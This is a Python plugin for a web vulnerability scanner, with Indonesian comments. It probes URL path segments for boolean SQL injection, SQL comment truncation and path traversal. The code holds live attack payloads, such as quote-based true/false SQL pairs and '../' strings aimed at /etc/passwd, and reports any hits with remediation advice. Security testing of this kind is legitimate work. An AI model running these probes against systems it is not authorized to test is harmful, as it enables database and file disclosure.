"""PoC: parameter pada segmen path, dengan inferensi charset lebih dulu.

Banyak aplikasi menaruh identifier di path (/history/number/data/1) alih-alih
query string, sehingga modul berbasis parameter query tidak menyentuhnya.
Modul ini menyisir endpoint hasil crawl, menandai segmen yang terlihat seperti
identifier, lalu menguji apakah segmen itu masuk ke query.

Urutannya sengaja hemat: satu probe penanda untuk membuang parameter yang
diabaikan, lalu empat karakter sentuh. Keluarga payload hanya dicoba bila
karakternya diterima, jadi aplikasi berfilter ketat tidak menghabiskan budget.
"""
from __future__ import annotations

import re
from urllib.parse import quote, urlsplit, urlunsplit

from core.plugin_api import Severity
from core.poc_api import PocFinding, PocPlugin, Status

SEG_RX = re.compile(r"^[A-Za-z0-9_\-]{2,40}$")
MARK = "zz9q"
CHARS = ("'", "=", "-", "/")
BOOLEAN = (
    ("{s}' AND '1'='1", "{s}' AND '1'='2"),
    ("{s}' AND 1=1-- ", "{s}' AND 1=2-- "),
    ("{s} AND 1=1", "{s} AND 1=2"),
)
LFI = ("../../../../../../etc/passwd", "....//....//....//etc/passwd")
CAP = 60

STATIC = {
    "lobby", "history", "number", "deposit", "support", "referral", "promotion",
    "slot", "lottery", "casino", "poker", "bola", "esports", "arcade", "download",
    "vip", "register", "rules", "news", "data", "param", "json", "post",
    "ceklogin", "verifpin", "assets", "mobile", "game", "minigame",
}


def _swap(url: str, index: int, value: str) -> str:
    parts = urlsplit(url)
    segments = parts.path.split("/")
    if index >= len(segments):
        return url
    segments[index] = value
    return urlunsplit((parts.scheme, parts.netloc, "/".join(segments), "", ""))


class SegmentProbe(PocPlugin):
    id = "sqli.segment"
    name = "Path-segment parameter probe"
    description = ("Menguji segmen path yang berbentuk identifier: membuang "
                   "parameter yang diabaikan, menyimpulkan karakter yang "
                   "diterima, lalu memastikan boolean SQLi dan traversal.")
    version = "0.1.0"
    author = "XHackGuard"
    order = 40
    enabled_by_default = True

    def run(self, ctx) -> None:
        spent = 0
        done = set()
        for endpoint in list(ctx.endpoints())[:200]:
            if spent >= CAP:
                ctx.log("sqli.segment: batas request tercapai")
                return
            url = endpoint.url
            segments = urlsplit(url).path.split("/")
            for index, segment in enumerate(segments):
                if not SEG_RX.match(segment) or segment.lower() in STATIC:
                    continue
                key = (url.split("?")[0], index)
                if key in done:
                    continue
                done.add(key)
                if spent >= CAP:
                    return
                spent += self._probe(ctx, url, index, spent)

    def _probe(self, ctx, url: str, index: int, spent: int) -> int:
        base = ctx.get(_swap(url, index, MARK))
        if base is None or not base.status or base.status >= 400:
            return 1
        if ctx.is_soft(base):
            return 1
        base_len = len(base.body)
        spent = 1

        allowed = set()
        for char in CHARS:
            probe = ctx.get(_swap(url, index, quote(MARK + char, safe="")))
            spent += 1
            if probe is None or not probe.status:
                continue
            if probe.status == base.status and abs(len(probe.body) - base_len) <= 8:
                allowed.add(char)
        if not allowed:
            return spent

        ctx.log("sqli.segment: " + url + " charset=" + "".join(sorted(allowed)))

        if "'" in allowed and "=" in allowed:
            for truthy, falsy in BOOLEAN:
                hit = ctx.get(_swap(url, index, quote(truthy.format(s=MARK), safe="")))
                miss = ctx.get(_swap(url, index, quote(falsy.format(s=MARK), safe="")))
                spent += 2
                if hit is None or miss is None:
                    continue
                if not hit.status or not miss.status:
                    continue
                if abs(len(hit.body) - len(miss.body)) > 20:
                    self._sql(ctx, url, index, truthy, falsy, hit, miss)
                    break

        if "-" in allowed:
            probe = ctx.get(_swap(url, index, quote(MARK + "-- ", safe="")))
            spent += 1
            if probe is not None and probe.status == 200 \
                    and abs(len(probe.body) - base_len) > 50:
                self._idor(ctx, url, index, base_len, len(probe.body), probe)

        if "/" in allowed:
            for payload in LFI:
                probe = ctx.get(_swap(url, index, quote(payload, safe="")))
                spent += 1
                if probe is not None and probe.status == 200 \
                        and (b"root:x:0:0" in probe.body or b"bin/bash" in probe.body):
                    self._lfi(ctx, url, index, payload, probe)
                    break

        return spent

    def _report(self, ctx, **kwargs):
        finding = PocFinding(plugin_id=self.id, **kwargs)
        finding.request = ctx.curl(finding.method, finding.url)
        ctx.report(finding)

    def _sql(self, ctx, url, index, truthy, falsy, hit, miss) -> None:
        self._report(
            ctx,
            title="SQL injection boolean pada segmen path",
            severity=Severity.HIGH,
            status=Status.LIKELY,
            confidence="high",
            category="injection",
            url=_swap(url, index, truthy.format(s=MARK)),
            method="GET",
            evidence=(f"{truthy} -> {len(hit.body)} byte\n"
                      f"{falsy} -> {len(miss.body)} byte"),
            response=ctx.evidence_block(hit, miss),
            description=("Nilai benar dan salah pada segmen path menghasilkan "
                         "panjang respons berbeda, jadi segmen itu masuk ke "
                         "query tanpa binding."),
            impact="Basis data terbaca, termasuk kredensial pengguna.",
            remediation="Gunakan prepared statement untuk identifier di path.",
            cwe="CWE-89",
            owasp="A03:2021",
            tags=["sqli", "path-segment"],
        )

    def _idor(self, ctx, url, index, base_len, hit_len, probe) -> None:
        self._report(
            ctx,
            title="Klausa query terpotong komentar pada segmen path",
            severity=Severity.MEDIUM,
            status=Status.OBSERVED,
            confidence="medium",
            category="access-control",
            url=_swap(url, index, quote(MARK + "-- ", safe="")),
            method="GET",
            evidence=f"baseline {base_len} byte -> payload {hit_len} byte",
            response=ctx.evidence_block(probe, probe),
            description=("Komentar SQL memotong sisa klausa, termasuk filter "
                         "pemilik data."),
            impact="Data pengguna lain terbaca dengan menebak identifier.",
            remediation="Ikat ulang scope pemilik setelah parameter.",
            cwe="CWE-639",
            owasp="A01:2021",
            tags=["idor", "path-segment"],
        )

    def _lfi(self, ctx, url, index, payload, probe) -> None:
        self._report(
            ctx,
            title="Path traversal pada segmen path",
            severity=Severity.HIGH,
            status=Status.CONFIRMED,
            confidence="high",
            category="injection",
            url=_swap(url, index, quote(payload, safe="")),
            method="GET",
            evidence=payload,
            response=ctx.evidence_block(probe, probe),
            description="Segmen path menerima traversal dan mengembalikan berkas sistem.",
            impact="Kredensial konfigurasi dan kode sumber terbaca.",
            remediation="Normalisasi path dan batasi ke direktori yang diizinkan.",
            cwe="CWE-22",
            owasp="A01:2021",
            tags=["lfi", "path-segment"],
        )
